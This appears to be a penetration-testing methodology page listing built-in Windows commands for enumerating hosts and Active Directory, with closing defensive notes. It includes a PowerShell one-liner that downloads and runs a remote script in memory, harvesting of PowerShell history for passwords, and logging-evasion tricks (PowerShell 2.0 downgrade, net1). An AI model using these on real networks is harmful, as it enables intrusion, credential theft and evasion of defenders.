---
layout: book
title: "Living off the Land"
subtitle: "Enumerate Active Directory with only the tools already on the host: cmd, PowerShell, WMI, net, dsquery and LDAP filters"
permalink: /methodology/ad-enumeration/living-off-the-land/
---

Sometimes you cannot upload tools and cannot download them. In that case the built-in Windows components are enough to map the domain. Every command on this page ships with Windows. The trade-off is that many of them are monitored, so use them deliberately.

## Host and network recon

| Command | Result |
| --- | --- |
| `hostname` | Prints the computer name |
| `[System.Environment]::OSVersion.Version` | OS version and revision (PowerShell) |
| `wmic qfe get Caption,Description,HotFixID,InstalledOn` | Installed patches and hotfixes |
| `ipconfig /all` | Network adapter state and configuration |
| `set` | Environment variables for the session (cmd) |
| `echo %USERDOMAIN%` | The domain the host belongs to (cmd) |
| `echo %LOGONSERVER%` | The DC the host checks in with (cmd) |
| `systeminfo` | Most of the above in one command |

## PowerShell essentials

| Cmdlet | What it does |
| --- | --- |
| `Get-Module` | Lists modules loaded or available for use |
| `Get-ExecutionPolicy -List` | Execution policy for each scope |
| `Set-ExecutionPolicy Bypass -Scope Process` | Changes the policy for the current process only. It reverts when the process exits, so it leaves no permanent change |
| `Get-ChildItem Env: \| ft Key,Value` | Environment values such as paths, users and computer information |
| `Get-Content $env:APPDATA\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt` | The current user's PowerShell history. History often holds passwords, paths to scripts, or config files |
| `powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('URL'); COMMANDS"` | Downloads a script and runs it in memory |

PowerShell history is one of the most useful files on a host. Check it for every user you can read.

### Downgrading PowerShell

Windows often still ships PowerShell 2.0. Script block logging and module logging were introduced in later versions, so an old engine can run commands without writing to those logs. Check the version first:

```powershell
Get-Host
```

Start the old engine:

```powershell
powershell.exe -version 2
```

Then check `Get-Host` again. The version now reads `2.0`. Note the trade-off: a downgrade can also break scripts that depend on newer features, and defenders increasingly alert on the downgrade itself. Check whether the downgrade is logged in the **Applications and Services Logs > Microsoft > Windows > PowerShell > Operational** log before you rely on it.

## Checking defences

Firewall state:

```text
netsh advfirewall show allprofiles
```

Defender service state (cmd):

```text
sc query windefend
```

Defender status and configuration (PowerShell):

```powershell
Get-MpComputerStatus
```

## Am I alone on this host?

Before you act on a host you have just logged on to, check whether someone else is using it. If you start taking actions from a machine someone is working on, they may notice.

```text
qwinsta
```

Output shows the session list. The `>` marks your session. `Active` on a console or RDP session means another person is logged on.

## Network information

These commands show the host's neighbours and routes. They also help find pivot points into other network segments.

| Command | Description |
| --- | --- |
| `arp -a` | Hosts in the ARP cache |
| `ipconfig /all` | Adapter settings, including the subnet |
| `route print` | IPv4 and IPv6 routing table: known networks and layer-three routes |
| `netsh advfirewall show allprofiles` | Firewall profile status |

## WMI

WMI is the Windows management engine. It gets information from local and remote hosts, and runs administrative tasks. Use `/format:list` for readable output.

```powershell
wmic qfe get Caption,Description,HotFixID,InstalledOn
wmic computersystem get Name,Domain,Manufacturer,Model,Username,Roles /format:List
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

What each shows:

- `computersystem`: basic host information and the logged-on user.
- `process list`: every running process.
- `ntdomain list`: the domain, its forest name and its domain controllers.
- `useraccount list`: local accounts and domain accounts that have logged on to the device.
- `group list`: local groups.
- `sysaccount list`: accounts used as service accounts.

Query the domain and its trusts from one host:

```powershell
wmic ntdomain get Caption,Description,DnsForestName,DomainName,DomainControllerAddress
```

The output lists the local domain, child domains and any external forest the domain trusts. This is a quick check for trust relationships without the AD module.

## Net commands

`net` commands return users, groups, hosts, password requirements and DCs. They are watched by EDR products, so run them sparingly and only after you know what you need.

| Command | Description |
| --- | --- |
| `net accounts` | Local password requirements |
| `net accounts /domain` | Domain password and lockout policy |
| `net group /domain` | Domain groups |
| `net group "Domain Admins" /domain` | Members of Domain Admins |
| `net group "domain computers" /domain` | Computers joined to the domain |
| `net group "Domain Controllers" /domain` | Domain controller computer accounts |
| `net group GROUP_NAME /domain` | Members of a named domain group |
| `net groups /domain` | Domain groups (alternative spelling) |
| `net localgroup` | Local groups |
| `net localgroup administrators /domain` | Members of the local Administrators group, including Domain Admins |
| `net localgroup Administrators` | Members of the local Administrators group on this host |
| `net localgroup administrators USERNAME /add` | Adds a user to the local Administrators group (a change, only with permission) |
| `net share` | Shares on the current host |
| `net user ACCOUNT_NAME /domain` | Details for one domain account |
| `net user /domain` | All domain users |
| `net user %username%` | The current user |
| `net use X: \\COMPUTER\SHARE` | Maps a share to a drive letter |
| `net view` | Computers in the domain |
| `net view /all /domain[:DOMAIN]` | Shares across the domain |
| `net view \\COMPUTER /ALL` | Shares on one computer |
| `net view /domain` | Computers in the domain |

### The net1 variant

Typing `net1` in place of `net` runs the same function. Some detection rules match only on `net.exe`, so this is a known way to avoid those rules. It is a detection-evasion technique, not a fix: an analyst who searches for `net1` will still find it, and it does nothing about process-creation logging.

## dsquery

dsquery is a built-in tool that searches AD objects. Its DLL is `C:\Windows\System32\dsquery.dll`.

```powershell
dsquery user
dsquery computer
dsquery * "CN=Users,DC=CORP,DC=LOCAL"
```

Combine dsquery with an LDAP filter. This lists enabled accounts with `PASSWD_NOTREQD` set. The `32` is the UAC bit for that flag:

```powershell
dsquery * -filter "(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=32))" -attr distinguishedName userAccountControl
```

Find domain controllers by the server trust account flag (`8192`):

```powershell
dsquery * -filter "(userAccountControl:1.2.840.113556.1.4.803:=8192)" -limit 5 -attr sAMAccountName
```

## LDAP filters

LDAP filters combine object class and attribute tests. These patterns work in dsquery, the AD module, ldapsearch, windapsearch and most other tools.

### userAccountControl bitmask

`userAccountControl` is a bitmask. Each bit is a flag, and you match a flag with the OID `1.2.840.113556.1.4.803` (bitwise AND).

| Decimal | Flag | Why you care |
| --- | --- | --- |
| 2 | ACCOUNTDISABLE | Disabled accounts |
| 32 | PASSWD_NOTREQD | No minimum password length applies |
| 64 | PASSWD_CANT_CHANGE | The user cannot change their password |
| 128 | ENCRYPTED_TEXT_PWD_ALLOWED | Reversible encryption is enabled |
| 8192 | SERVER_TRUST_ACCOUNT | Domain controllers |
| 65536 | DONT_EXPIRE_PASSWORD | Password never expires |
| 524288 | TRUSTED_FOR_DELEGATION | Unconstrained delegation |
| 4194304 | DONT_REQ_PREAUTH | AS-REP roastable (Kerberos pre-authentication off) |
| 16777216 | TRUSTED_TO_AUTH_FOR_DELEGATION | Constrained delegation with protocol transition |

Values from the table can be used directly in a filter. Find accounts that do not require pre-authentication:

```text
(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))
```

### Matching OIDs

| OID | Meaning |
| --- | --- |
| `1.2.840.113556.1.4.803` | Bitwise AND: every bit in the value must match |
| `1.2.840.113556.1.4.804` | Bitwise OR: any bit in the value can match |
| `1.2.840.113556.1.4.1941` | Matches the DN of an object, including ownership and membership through the chain |

### Logical operators

Combine criteria with `&` (and), `|` (or) and `!` (not). The filter below finds users who can change their password. Requiring that bit to be clear is the `!`:

```text
(&(objectClass=user)(!userAccountControl:1.2.840.113556.1.4.803:=64))
```

The first condition here requires the object to be a user. The second requires the 64 bit (PASSWD_CANT_CHANGE) to be unset.

## Defensive notes

- Most of these commands leave event log entries (process creation, PowerShell script block logging, and LDAP queries when auditing is on). Turn those logs on and forward them.
- Restrict who can read the PowerShell history of other users.
- Review which users are logged on to servers, not only workstations.
